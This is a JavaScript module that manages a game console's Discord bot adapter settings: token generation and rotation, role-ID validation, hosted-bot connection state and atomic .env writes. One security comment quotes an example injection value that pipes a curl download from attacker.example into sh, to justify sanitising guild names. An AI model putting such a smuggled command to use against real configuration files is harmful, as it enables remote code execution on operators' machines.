import { randomBytes } from "node:crypto";
import { mkdirSync, writeFileSync, chmodSync, chownSync, renameSync, rmSync, statSync, unlinkSync } from "node:fs";
import { dirname, resolve } from "node:path";
import { discordAdapterEnabled, discordRoleMappingFromEnv } from "./adapter.js";
import { readDiscordBotApiToken } from "./routes.js";
import { updateEnvFileValues } from "../../services/envFile.js";
import { MANAGED_ENV_KEYS, HOSTED_BOT_CLIENT_SECRET_KEY, applySavedDiscordSettings } from "./managedEnv.js";
import { hostedServiceConfigured } from "./autoInvite.js";
import { hostedControlConfigured } from "./hostedControlClient.js";
import { clearControlKeys, dropPendingControlKey, mintControlKey, renamePendingControlKey, settleControlKey } from "./hostedControlKey.js";

const SNOWFLAKE_PATTERN = /^\d{15,21}$/;
const DEFAULT_TOKEN_FILE = "runtime/secrets/discord-adapter-token.txt";

// One queue for every function below that changes adapter state, so a check
// ("is the adapter already enabled?") and the writes that depend on it cannot
// interleave with another request's. The exported functions take the queue;
// the *Now functions assume the caller already holds it.
let stateQueue = Promise.resolve();

function withStateLock(change) {
  const result = stateQueue.then(change);
  stateQueue = result.then(() => undefined, () => undefined);
  return result;
}

// Replaces the token file and the matching .env keys as one change. The new
// token is staged beside the file and only renamed over it once .env has been
// written, so a failed write leaves the previous token in force.
async function writeTokenAndEnv(repoRoot, token, entries) {
  const tokenFile = resolve(repoRoot, DEFAULT_TOKEN_FILE);
  mkdirSync(dirname(tokenFile), { recursive: true });
  const stagedFile = `${tokenFile}.${randomBytes(6).toString("hex")}.tmp`;
  try {
    writeFileSync(stagedFile, `${token}\n`, { mode: 0o600, flag: "wx" });
    try { chmodSync(stagedFile, 0o600); } catch {}
    // Keep the existing file's owner: a rename would otherwise change it.
    try { const current = statSync(tokenFile); chownSync(stagedFile, current.uid, current.gid); } catch {}
    await updateEnvFileValues(repoRoot, entries);
    renameSync(stagedFile, tokenFile);
  } finally {
    rmSync(stagedFile, { force: true });
  }
  return tokenFile;
}

// Server-side allowlist for the persisted deployment choice -- never trust
// a request-body value verbatim into .env (same discipline as
// MANAGED_ENV_KEYS itself: the set of values this key can ever hold is
// fixed here, not derived from arbitrary caller input).
function normalizeDeploymentChoice(value) {
  return value === "hosted" || value === "self-hosted" ? value : null;
}

export function validateDiscordRoleIds(rawValue) {
  const trimmed = String(rawValue || "").trim();
  if (!trimmed) return { ok: true, roleIds: [] };
  const parts = trimmed.split(",").map((part) => part.trim()).filter(Boolean);
  const invalid = parts.filter((part) => !SNOWFLAKE_PATTERN.test(part));
  if (invalid.length) return { ok: false, error: `Invalid Discord role ID(s): ${invalid.join(", ")}. Expected 15-21 digit numeric IDs.` };
  return { ok: true, roleIds: parts };
}

export function readDiscordBotSettingsState(config) {
  const mapping = discordRoleMappingFromEnv();
  const token = readDiscordBotApiToken(config);
  return {
    enabled: discordAdapterEnabled(config),
    roleIds: {
      player: mapping.playerRoleIds,
      moderator: mapping.moderatorRoleIds,
      admin: mapping.adminRoleIds
    },
    tokenConfigured: Boolean(token),
    deploymentChoice: normalizeDeploymentChoice(process.env[MANAGED_ENV_KEYS.deploymentChoice] || null),
    hostedBotConnectedGuildId: process.env[MANAGED_ENV_KEYS.hostedBotConnectedGuildId] || null,
    hostedBotConnectedGuildName: process.env[MANAGED_ENV_KEYS.hostedBotConnectedGuildName] || null,
    // "Connect to hosted bot" has its own, independent Discord Application
    // (Client ID/Secret/Redirect URI), deliberately NOT the console-sign-in one
    // (Settings -> Discord OAuth). The Client ID and Redirect URI are safe to
    // return (like tokenConfigured above, they are not secrets); the client
    // secret itself is never returned.
    hostedBotOAuthConfigured: Boolean(config.discordHostedBotOAuthClientId && config.discordHostedBotOAuthClientSecret && config.discordHostedBotOAuthRedirectUri),
    hostedBotOAuthClientId: config.discordHostedBotOAuthClientId || null,
    hostedBotOAuthRedirectUri: config.discordHostedBotOAuthRedirectUri || null,
    // Safe to return: a Discord client_id is not a secret (like
    // hostedBotOAuthClientId above). Lets the frontend build its "Add to
    // Discord" invite link from the real, possibly overridden backend value
    // instead of hardcoding the default a second time.
    autoInviteDiscordClientId: config.autoInviteDiscordClientId,
    // False while the hosted bot service's endpoints are not set on this
    // console (they have no built-in default); the wizard then shows a plain
    // note instead of offering a hosted action that would be refused.
    hostedServiceConfigured: hostedServiceConfigured(config),
    // Whether the service can be asked about this connection
    // (hostedRegistration.js). The page asks only then.
    hostedControlConfigured: hostedControlConfigured(config)
  };
}

// persistHostedBotConnectedGuild: records which guild the console is connected
// to, so "Connected to hosted bot for {name}" survives a page reload instead of
// being in-memory UI state. Called by the /register route handler (server.js)
// only after mentat-backend's own response confirms the registration
// succeeded.
//
// guildId is the OAuth-verified id already checked against the caller's
// owned-guild set by the route handler before this is ever called --
// nothing here re-derives authorization from it. guildName is a caller-
// supplied display label ONLY (the request body's `guildName`, sent by
// DiscordBotSection's own guild picker, which got it from the same
// OAuth-verified owned-guilds list) -- it is never used for any
// authorization decision, only rendered back as plain text, so this
// deliberately does not attempt to independently re-verify it against
// Discord. Trimmed and length-capped (Discord's own guild-name limit is
// 100 characters) before being written, same defensive-input discipline as
// validateDiscordRoleIds() above -- free text from an external service
// should never be written to .env unbounded.
// guildName is attacker-controllable free text (any Discord user who owns a
// guild picks its display name) and is written to .env, which
// runtime/scripts/start-all.sh (and sibling scripts) `. ./.env` inside
// `set -a; ...; set +a`: a real bash *source*, not a passive read. A name such
// as `Evil$(curl attacker.example|sh)Server` written into a double-quoted .env
// line would run as a shell command with the script's privileges, and the
// attacker is any Discord user with Manage Server permission in a guild the
// operator owns or administers, not the operator. envFile.js's quoteEnv() only
// escapes '"', '\' and control characters, so it cannot be relied on alone.
// This is therefore an ALLOWLIST rather than a blocklist: the value is
// display-only (never used for authorization, see this function's own
// callers), so keeping only Unicode letters, digits, a literal space and a
// small set of safe punctuation excludes every shell metacharacter (`$`,
// backtick, parens, brackets, braces, quotes, `;`, `|`, `&`, `<`, `>`, `\`,
// `=`, `~`, `*`) by construction, not by name.
//
// The whitespace in the allowlist is a literal space, not `\s`: in a JS regex
// `\s` also matches \n, \r, \t, \v, \f and the Unicode line and paragraph
// separators U+2028/U+2029. Bash sourcing does not turn quoteEnv()'s
// JSON-escaped "\n" back into a real newline, but Docker Compose's separate
// .env parser (used for ${VAR} interpolation in docker-compose.web.yml) does,
// so every control character has to be rejected, not just shell
// metacharacters.
function sanitizeEnvDisplayValue(value) {
  return value.replace(/[^\p{L}\p{N} .,'!?_-]/gu, "");
}

//
// controlKeyRef names the control key this registration carried, if any. The
// result's `controlKey` then says what became of it (see settleControlKey).
export function persistHostedBotConnectedGuild(config, guild) {
  return withStateLock(() => persistConnectedGuildNow(config, guild));
}

async function persistConnectedGuildNow(config, { guildId, guildName, controlKeyRef } = {}) {
  const safeGuildId = String(guildId || "").trim();
  const safeGuildName = sanitizeEnvDisplayValue(String(guildName || "").trim()).slice(0, 100) || safeGuildId;
  if (!safeGuildId) return { ok: false };
  await updateEnvFileValues(config.repoRoot, {
    [MANAGED_ENV_KEYS.hostedBotConnectedGuildId]: safeGuildId,
    [MANAGED_ENV_KEYS.hostedBotConnectedGuildName]: safeGuildName
  });
  // Mirror into the RUNNING process too -- same reasoning as every other
  // mirror in this file: readDiscordBotSettingsState() reads process.env
  // directly, and this write deliberately never triggers a container
  // recreate (registering a guild with the hosted bot doesn't need one),
  // so without this a GET immediately after registering, in this same
  // process, would still report the previous value (or none) until a
  // restart that may never happen.
  process.env[MANAGED_ENV_KEYS.hostedBotConnectedGuildId] = safeGuildId;
  process.env[MANAGED_ENV_KEYS.hostedBotConnectedGuildName] = safeGuildName;
  const controlKey = settleControlKey(config, safeGuildId, controlKeyRef);
  return controlKeyRef ? { ok: true, controlKey } : { ok: true };
}

// clearHostedBotConnectedGuild: the counterpart to
// persistHostedBotConnectedGuild() above. Without it "Connected to hosted bot
// for {name}" would keep showing after it stops being true: when the adapter
// token is regenerated (mentat's registration is keyed to the old token, which
// is now invalid) or the operator switches back to "self-hosted". Those are
// the only two callers; see their own comments. Writes empty strings (the same
// convention as the directToken clearing), which readDiscordBotSettingsState()'s
// `|| null` reads treat as never having been set.
export function clearHostedBotConnectedGuild(config) {
  return withStateLock(() => clearConnectedGuildNow(config));
}

async function clearConnectedGuildNow(config) {
  await updateEnvFileValues(config.repoRoot, {
    [MANAGED_ENV_KEYS.hostedBotConnectedGuildId]: "",
    [MANAGED_ENV_KEYS.hostedBotConnectedGuildName]: ""
  });
  // Mirror into the RUNNING process too -- same reasoning as every other
  // mirror in this file.
  process.env[MANAGED_ENV_KEYS.hostedBotConnectedGuildId] = "";
  process.env[MANAGED_ENV_KEYS.hostedBotConnectedGuildName] = "";
  // The control key belongs to the connection and ends with it.
  clearControlKeys(config);
  return { ok: true };
}

// The control key for one registration ({ registerUrl, consoleUrl, adapterToken }),
// saved before it is sent: { ref, key }, or null when none is to be sent. The next
// two follow it through an auto-invite.
export function mintHostedControlKey(config, registration) {
  return withStateLock(() => mintControlKey(config, registration));
}

export function followHostedControlKey(config, from, to) {
  return withStateLock(() => renamePendingControlKey(config, from, to));
}

export function dropHostedControlKey(config, ref) {
  return withStateLock(() => dropPendingControlKey(config, ref));
}

// Records a connection the hosted bot service reports as confirmed. Refused once
// the token that service was given has been replaced or deleted: the connection
// would be shown although it can no longer work.
export function confirmHostedBotConnection(config, guild) {
  return withStateLock(() => hostedBotTokenShared()
    ? persistConnectedGuildNow(config, guild)
    : { ok: false, reason: "token_replaced" });
}

// markHostedBotTokenShared: call before the current token is sent to the
// hosted bot service, so that it can be replaced later even if the console
// stops while the request is in flight.
export function markHostedBotTokenShared(config) {
  return withStateLock(async () => {
    await updateEnvFileValues(config.repoRoot, { [MANAGED_ENV_KEYS.hostedBotTokenShared]: "true" });
    process.env[MANAGED_ENV_KEYS.hostedBotTokenShared] = "true";
  });
}

const hostedBotTokenShared = () => process.env[MANAGED_ENV_KEYS.hostedBotTokenShared] === "true";
const hostedBotConnected = () => Boolean(process.env[MANAGED_ENV_KEYS.hostedBotConnectedGuildId]);

// revokeUnconfirmedHostedBotToken: a connection attempt ended without a
// confirmed connection, so the token it shared is replaced. An already
// confirmed connection keeps its token.
//
// An adapter that only the hosted setup turned on (recorded when it did, hosted
// choice, no role IDs mapped, nothing connected) is switched off again, so the wizard starts over
// at step 1 instead of showing a bot that is enabled but connected to nothing.
// An adapter with roles mapped stays enabled: the operator set that up.
// Returns { tokenReplaced, disabled }.
export function revokeUnconfirmedHostedBotToken(config) {
  return withStateLock(async () => {
    if (!hostedBotTokenShared() || hostedBotConnected()) return { tokenReplaced: false, disabled: false };
    await regenerateTokenNow(config);
    const disabled = enabledOnlyByHostedSetup(config);
    if (disabled) await disableAdapterNow(config);
    return { tokenReplaced: true, disabled };
  });
}

function enabledOnlyByHostedSetup(config) {
  if (!discordAdapterEnabled(config)) return false;
  // Recorded when the hosted setup turned the adapter on; an adapter that an operator
  // enabled themselves, before choosing the hosted bot, is not undone here.
  if (process.env[MANAGED_ENV_KEYS.hostedBotSetupEnabled] !== "true") return false;
  if (normalizeDeploymentChoice(process.env[MANAGED_ENV_KEYS.deploymentChoice] || null) !== "hosted") return false;
  const { playerRoleIds, moderatorRoleIds, adminRoleIds, ownerRoleIds } = discordRoleMappingFromEnv();
  return playerRoleIds.length + moderatorRoleIds.length + adminRoleIds.length + ownerRoleIds.length === 0;
}

// Switching to self-hosted ends any hosted bot connection. A token the hosted
// service has been given is replaced; either way the connection shown in the
// console is cleared. Returns whether the token was replaced.
async function leaveHostedBotNow(config) {
  if (!hostedBotTokenShared() && !hostedBotConnected()) {
    await clearConnectedGuildNow(config);
    return false;
  }
  await regenerateTokenNow(config);
  return true;
}

// enableDiscordBotAdapter: validates role IDs, generates a fresh token ("Enable"
// always overwrites, never conditionally reuses an abandoned manual attempt's
// file), and writes the secret file and every managed .env key through
// writeTokenAndEnv(). Returns the plaintext token so the route handler can hand
// it to the frontend exactly once, immediately after generation;
// readDiscordBotSettingsState() never returns it on later reads, since the
// token file's own content is the only persistent copy.
export function enableDiscordBotAdapter(config, roleIdsByTier = {}, options = {}) {
  return withStateLock(() => enableAdapterNow(config, roleIdsByTier, options));
}

async function enableAdapterNow(config, roleIdsByTier, options) {
  const repoRoot = config.repoRoot;
  const token = randomBytes(32).toString("hex");

  const entries = [
    [MANAGED_ENV_KEYS.enabled, "true"],
    [MANAGED_ENV_KEYS.tokenFile, DEFAULT_TOKEN_FILE],
    // Clear any direct manual-setup token -- see MANAGED_ENV_KEYS.directToken's
    // own comment for why.
    [MANAGED_ENV_KEYS.directToken, ""],
    [MANAGED_ENV_KEYS.hostedBotTokenShared, ""],
    // Whether this enable is the hosted setup's own (options.byHostedSetup): an
    // enable by the operator clears the record.
    [MANAGED_ENV_KEYS.hostedBotSetupEnabled, options.byHostedSetup ? "true" : ""],
    [MANAGED_ENV_KEYS.player, (roleIdsByTier.player || []).join(",")],
    [MANAGED_ENV_KEYS.moderator, (roleIdsByTier.moderator || []).join(",")],
    [MANAGED_ENV_KEYS.admin, (roleIdsByTier.admin || []).join(",")]
  ];
  // Only persist deploymentChoice when a valid value was supplied; an
  // omitted or invalid value leaves whatever was already persisted untouched
  // instead of clobbering it with an empty string.
  const normalizedChoice = normalizeDeploymentChoice(options.deploymentChoice);
  if (normalizedChoice) entries.push([MANAGED_ENV_KEYS.deploymentChoice, normalizedChoice]);
  const tokenFile = await writeTokenAndEnv(repoRoot, token, Object.fromEntries(entries));

  // Mirror the values every other part of this feature reads directly from
  // process.env into the RUNNING process too: writing .env on disk does not
  // change what an already-running Node process sees.
  //
  // `enabled`: without it discordAdapterEnabled() keeps evaluating false in
  // THIS process, so a second /enable POST would mint a second fresh token.
  //
  // The cleared direct token: without it readDiscordBotApiToken() (which also
  // reads process.env directly) keeps returning a stale direct value.
  //
  // The token FILE PATH: readDiscordBotApiToken() reads
  // process.env.DUNE_DISCORD_ADAPTER_TOKEN_FILE directly, so without it a fresh
  // install's first enable would report tokenConfigured:false until a restart,
  // even though the token file was just written. Mirror the resolved ABSOLUTE
  // path (the `tokenFile` this function just wrote to), not the relative
  // DEFAULT_TOKEN_FILE written to .env: readDiscordBotApiToken() does a bare
  // readFileSync() with no resolve() against repoRoot, so a relative value
  // would only work while the working directory happens to be repoRoot.
  //
  // The 3 role-ID keys: discordRoleMappingFromEnv() (adapter.js) also reads
  // process.env directly, so without them a GET of the settings state would
  // report the role IDs from before this call.
  process.env[MANAGED_ENV_KEYS.enabled] = "true";
  process.env[MANAGED_ENV_KEYS.directToken] = "";
  process.env[MANAGED_ENV_KEYS.tokenFile] = tokenFile;
  process.env[MANAGED_ENV_KEYS.hostedBotTokenShared] = "";
  process.env[MANAGED_ENV_KEYS.hostedBotSetupEnabled] = options.byHostedSetup ? "true" : "";
  process.env[MANAGED_ENV_KEYS.player] = (roleIdsByTier.player || []).join(",");
  process.env[MANAGED_ENV_KEYS.moderator] = (roleIdsByTier.moderator || []).join(",");
  process.env[MANAGED_ENV_KEYS.admin] = (roleIdsByTier.admin || []).join(",");
  if (normalizedChoice) process.env[MANAGED_ENV_KEYS.deploymentChoice] = normalizedChoice;
  // An operator choosing "self-hosted" is not using the hosted bot, so any
  // persisted "Connected to hosted bot for {name}" status must be cleared; that
  // lets "Connect to hosted bot" reappear if they later switch back to
  // "hosted" and register again. A first-time enable rarely has a connection to
  // clear, but this and updateDiscordBotRoleIds below both persist
  // deploymentChoice, so both clear it.
  if (normalizedChoice === "self-hosted") await clearConnectedGuildNow(config);

  return { ok: true, tokenFile: DEFAULT_TOKEN_FILE, token };
}

// disableDiscordBotAdapter: the counterpart to enableDiscordBotAdapter()
// above, returning the feature to "never configured". Fully resets every
// MANAGED_ENV_KEYS value this feature owns, rather than a soft toggle that
// leaves the old token/role IDs/choice sitting around, so an operator who
// disables and later re-enables goes through the wizard from a clean step 1,
// as on a fresh install.
export function disableDiscordBotAdapter(config) {
  return withStateLock(() => disableAdapterNow(config));
}

async function disableAdapterNow(config) {
  const repoRoot = config.repoRoot;
  const tokenFile = resolve(repoRoot, DEFAULT_TOKEN_FILE);
  // Best-effort: the token file may already be missing (never enabled, or a
  // manual DUNE_DISCORD_ADAPTER_TOKEN_FILE override pointing elsewhere) --
  // disabling must still succeed either way.
  try { unlinkSync(tokenFile); } catch {}

  await updateEnvFileValues(repoRoot, {
    [MANAGED_ENV_KEYS.enabled]: "false",
    [MANAGED_ENV_KEYS.directToken]: "",
    [MANAGED_ENV_KEYS.player]: "",
    [MANAGED_ENV_KEYS.moderator]: "",
    [MANAGED_ENV_KEYS.admin]: "",
    [MANAGED_ENV_KEYS.deploymentChoice]: "",
    [MANAGED_ENV_KEYS.hostedBotTokenShared]: "",
    [MANAGED_ENV_KEYS.hostedBotSetupEnabled]: ""
  });

  // Mirror into the RUNNING process too -- see enableDiscordBotAdapter()'s
  // own comment above for why this is necessary even though the recreate
  // task (launched by the route handler after this returns) is what makes
  // the change durable across a fresh process.
  process.env[MANAGED_ENV_KEYS.enabled] = "false";
  process.env[MANAGED_ENV_KEYS.directToken] = "";
  process.env[MANAGED_ENV_KEYS.player] = "";
  process.env[MANAGED_ENV_KEYS.moderator] = "";
  process.env[MANAGED_ENV_KEYS.admin] = "";
  process.env[MANAGED_ENV_KEYS.deploymentChoice] = "";
  process.env[MANAGED_ENV_KEYS.hostedBotTokenShared] = "";
  process.env[MANAGED_ENV_KEYS.hostedBotSetupEnabled] = "";

  // Any hosted-bot registration was keyed to the token/choice just wiped
  // above -- same reasoning as regenerateDiscordBotToken().
  await clearConnectedGuildNow(config);
  return { ok: true };
}

// revertHostedBotSetup: undoes what a failed one-click connection attempt
// changed on its own: an adapter it enabled is disabled again and the token it
// minted is deleted, and a deployment choice it switched is put back. Role IDs
// are left alone. Anything changed by someone else since is left as it is.
export function revertHostedBotSetup(config, setup) {
  return withStateLock(() => revertHostedBotSetupNow(config, setup));
}

async function revertHostedBotSetupNow(config, { mintedToken = "", choiceChanged = false, previousChoice = null } = {}) {
  const disabled = Boolean(mintedToken) && readDiscordBotApiToken(config) === mintedToken;
  const choiceRestored = choiceChanged && process.env[MANAGED_ENV_KEYS.deploymentChoice] === "hosted";
  const entries = {};
  if (disabled) {
    // Delete the token first: if the .env write below fails, no credential is
    // left behind.
    unlinkSync(resolve(config.repoRoot, DEFAULT_TOKEN_FILE));
    if (!hostedBotConnected()) clearControlKeys(config);
    entries[MANAGED_ENV_KEYS.enabled] = "false";
    entries[MANAGED_ENV_KEYS.hostedBotTokenShared] = "";
    entries[MANAGED_ENV_KEYS.hostedBotSetupEnabled] = "";
  }
  if (choiceRestored) entries[MANAGED_ENV_KEYS.deploymentChoice] = normalizeDeploymentChoice(previousChoice) || "";
  if (disabled || choiceRestored) {
    // The running console is put back even if .env cannot be written.
    Object.assign(process.env, entries);
    await updateEnvFileValues(config.repoRoot, entries);
  }
  return { disabled, choiceRestored };
}

// updateDiscordBotRoleIds: writes ONLY the 3 role-ID env keys, via the
// same atomic updateEnvFileValues() call, and never touches the token file
// or the enabled flag. This is deliberately a separate function from
// enableDiscordBotAdapter() above, not a code path inside it -- an admin
// editing role IDs on an already-enabled adapter must never, as a side
// effect, mint a fresh token and silently break the live bot: the frontend's
// "Save Role IDs" button would otherwise rotate the token on every role-ID
// edit.
export function updateDiscordBotRoleIds(config, roleIdsByTier = {}, options = {}) {
  return withStateLock(() => updateRoleIdsNow(config, roleIdsByTier, options));
}

async function updateRoleIdsNow(config, roleIdsByTier, options) {
  const entries = [
    [MANAGED_ENV_KEYS.player, (roleIdsByTier.player || []).join(",")],
    [MANAGED_ENV_KEYS.moderator, (roleIdsByTier.moderator || []).join(",")],
    [MANAGED_ENV_KEYS.admin, (roleIdsByTier.admin || []).join(",")]
  ];
  // Same only-write-when-valid rule as enableDiscordBotAdapter() above.
  const normalizedChoice = normalizeDeploymentChoice(options.deploymentChoice);
  if (normalizedChoice) entries.push([MANAGED_ENV_KEYS.deploymentChoice, normalizedChoice]);
  await updateEnvFileValues(config.repoRoot, Object.fromEntries(entries));
  // Mirror into the RUNNING process too, for the same reason
  // enableDiscordBotAdapter() does: discordRoleMappingFromEnv() reads
  // process.env directly, so without this a GET of the settings state would
  // report the role IDs from before this save. This is the function an admin
  // editing role IDs on an already-live adapter goes through.
  process.env[MANAGED_ENV_KEYS.player] = (roleIdsByTier.player || []).join(",");
  process.env[MANAGED_ENV_KEYS.moderator] = (roleIdsByTier.moderator || []).join(",");
  process.env[MANAGED_ENV_KEYS.admin] = (roleIdsByTier.admin || []).join(",");
  if (normalizedChoice) process.env[MANAGED_ENV_KEYS.deploymentChoice] = normalizedChoice;
  // This is the function the frontend's Save Role IDs button calls (see
  // DiscordBotSection.tsx's handleUpdateRoleIds), so it is the path an operator
  // takes to switch an already-connected console back to "self-hosted". They
  // are no longer using the hosted bot, so the persisted "Connected to hosted
  // bot for {name}" status is cleared, and "Connect to hosted bot" can
  // reappear if they switch back to "hosted".
  if (normalizedChoice === "self-hosted") {
    // Leaving the hosted bot makes the adapter the operator's own.
    await updateEnvFileValues(config.repoRoot, { [MANAGED_ENV_KEYS.hostedBotSetupEnabled]: "" });
    process.env[MANAGED_ENV_KEYS.hostedBotSetupEnabled] = "";
    if (await leaveHostedBotNow(config)) return { ok: true, tokenReplaced: true };
  }
  return { ok: true };
}

// setDeploymentChoice: persists deploymentChoice server-side the moment the
// operator picks "Hosted bot", BEFORE role IDs are entered or the adapter is
// enabled, so /oauth/start's deploymentChoice gate passes in time for "Add bot
// to Discord" (step 1, ahead of role config). Deliberately the smallest
// possible write: only this one key, no role IDs, no token, and no restart --
// nothing about the live adapter's runtime behavior depends on it (it only
// gates the hosted-bot OAuth routes, which read it from process.env, mirrored
// below like every other setter in this file).
export function setDeploymentChoice(config, choice) {
  return withStateLock(() => setDeploymentChoiceNow(config, choice));
}

async function setDeploymentChoiceNow(config, choice) {
  const normalizedChoice = normalizeDeploymentChoice(choice);
  if (!normalizedChoice) return { ok: false };
  await updateEnvFileValues(config.repoRoot, { [MANAGED_ENV_KEYS.deploymentChoice]: normalizedChoice });
  process.env[MANAGED_ENV_KEYS.deploymentChoice] = normalizedChoice;
  // Same reasoning as updateDiscordBotRoleIds() above -- switching to
  // self-hosted invalidates any existing hosted-bot connection.
  if (normalizedChoice === "self-hosted") {
    // Leaving the hosted bot makes the adapter the operator's own.
    await updateEnvFileValues(config.repoRoot, { [MANAGED_ENV_KEYS.hostedBotSetupEnabled]: "" });
    process.env[MANAGED_ENV_KEYS.hostedBotSetupEnabled] = "";
    if (await leaveHostedBotNow(config)) return { ok: true, tokenReplaced: true };
  }
  return { ok: true };
}

// regenerateDiscordBotToken: rewrites the token FILE's content (read fresh on
// every request by readDiscordBotApiToken(), so no restart is needed), and also
// clears any direct DUNE_DISCORD_ADAPTER_TOKEN value in .env (see
// MANAGED_ENV_KEYS.directToken's comment: otherwise an operator who set that
// var manually would be shown a fresh token that never becomes authoritative,
// because the untouched direct var still wins in readDiscordBotApiToken()'s
// precedence order).
//
// It also (re-)writes the token FILE PATH key (DUNE_DISCORD_ADAPTER_TOKEN_FILE)
// to DEFAULT_TOKEN_FILE, the path the fresh token was just written to. Without
// that, an operator whose .env has ONLY the legacy DUNE_BOT_API_TOKEN_FILE (a
// documented manual-setup path that predates this feature) would be shown a
// fresh token that readDiscordBotApiToken() (routes.js) never uses to
// authenticate: its precedence chain only reaches DUNE_BOT_API_TOKEN_FILE
// AFTER DUNE_DISCORD_ADAPTER_TOKEN_FILE, so the untouched legacy path would
// keep pointing at the old token. Writing the same value on every call is
// idempotent, and the in-process mirror below makes it authoritative in THIS
// process immediately.
//
// Returns the plaintext token for the same one-time-display reason as
// enableDiscordBotAdapter() above.
export function regenerateDiscordBotToken(config) {
  return withStateLock(() => regenerateTokenNow(config));
}

async function regenerateTokenNow(config) {
  const repoRoot = config.repoRoot;
  const token = randomBytes(32).toString("hex");
  const tokenFile = await writeTokenAndEnv(repoRoot, token, {
    [MANAGED_ENV_KEYS.directToken]: "",
    [MANAGED_ENV_KEYS.tokenFile]: DEFAULT_TOKEN_FILE,
    [MANAGED_ENV_KEYS.hostedBotTokenShared]: ""
  });
  // Mirror into the RUNNING process too (see enableDiscordBotAdapter()'s
  // comment above). Nothing else refreshes process.env for these vars, so
  // without these lines an operator who set DUNE_DISCORD_ADAPTER_TOKEN
  // directly, or whose process.env still has a stale or legacy token file path
  // from container start, would have the newly shown token ignored by this
  // running process. Mirror the resolved ABSOLUTE path (the `tokenFile` just
  // written to), as enableDiscordBotAdapter() does.
  process.env[MANAGED_ENV_KEYS.directToken] = "";
  process.env[MANAGED_ENV_KEYS.tokenFile] = tokenFile;
  process.env[MANAGED_ENV_KEYS.hostedBotTokenShared] = "";
  // Mentat's registration for this console is keyed to the OLD token, which
  // just became invalid, so the persisted "Connected to hosted bot for {name}"
  // status is no longer true (mentat will reject calls made with the stale
  // token), and it is the only thing hiding the "Connect to hosted bot" button.
  // Without clearing it, an operator who regenerates their token has no way
  // back into the registration flow.
  await clearConnectedGuildNow(config);
  return { ok: true, token };
}

// Re-reads the saved settings into the running console, in the same queue as
// the writes above.
export function reloadDiscordBotSettings(config) {
  return withStateLock(() => {
    applySavedDiscordSettings(config.repoRoot);
    config.discordHostedBotOAuthClientId = process.env.DISCORD_HOSTED_BOT_OAUTH_CLIENT_ID || "";
    config.discordHostedBotOAuthRedirectUri = process.env.DISCORD_HOSTED_BOT_OAUTH_REDIRECT_URI || "";
    const secret = String(process.env[HOSTED_BOT_CLIENT_SECRET_KEY] || "").trim();
    if (secret) config.discordHostedBotOAuthClientSecret = secret;
    return { ok: true };
  });
}

// applyDiscordBotEnableRequest: the token-safe entry point for the /enable
// route. enableDiscordBotAdapter() always mints a fresh token, whether or not
// the adapter was already enabled. /enable is gated by updates:apply
// (owner-only in the shipped policy, though an operator could widen it), while
// token regeneration is scoped to the owner-only
// settings:discord-bot-regenerate-token action because rotation is disruptive
// and irreversible; a repeat POST to /enable (for example the frontend's
// "Save" on an already-enabled adapter) must not silently re-mint the live
// token.
//
// Once the adapter is enabled, the request goes through
// updateDiscordBotRoleIds() (the token-safe function) instead, so repeat calls
// to /enable behave like /role-ids: safe, idempotent, no token rotation. A
// first-time enable (from disabled) goes through enableDiscordBotAdapter() and
// mints a token. tokenMinted tells the route handler whether to include
// `token` in its response.
export function applyDiscordBotEnableRequest(config, roleIdsByTier = {}, options = {}) {
  return withStateLock(() => applyEnableRequestNow(config, roleIdsByTier, options));
}

async function applyEnableRequestNow(config, roleIdsByTier, options) {
  if (discordAdapterEnabled(config)) {
    const result = await updateRoleIdsNow(config, roleIdsByTier, options);
    return { ok: result.ok, tokenMinted: false, ...(result.tokenReplaced ? { tokenReplaced: true } : {}) };
  }
  const result = await enableAdapterNow(config, roleIdsByTier, options);
  return { ok: result.ok, tokenMinted: true, token: result.token, tokenFile: result.tokenFile };
}

// discordAdminRoleIdsChanged: order-independent set comparison used by
// the /enable and /role-ids route handlers to decide whether a request
// is attempting to change which Discord roles map to the "admin"
// bot-command tier. Per policy.js, that tier grants nearly every
// non-self-scoped bot capability, so a request that changes it must not be
// open to an admin-tier console operator granting Discord-bot-admin
// capability to an arbitrary Discord role. A request that only touches
// player/moderator role IDs (this returns false) is not subject to that extra
// check.
export function discordAdminRoleIdsChanged(currentAdminRoleIds, requestedAdminRoleIds) {
  const current = new Set((currentAdminRoleIds || []).map(String));
  const requested = new Set((requestedAdminRoleIds || []).map(String));
  if (current.size !== requested.size) return true;
  for (const id of requested) {
    if (!current.has(id)) return true;
  }
  return false;
}
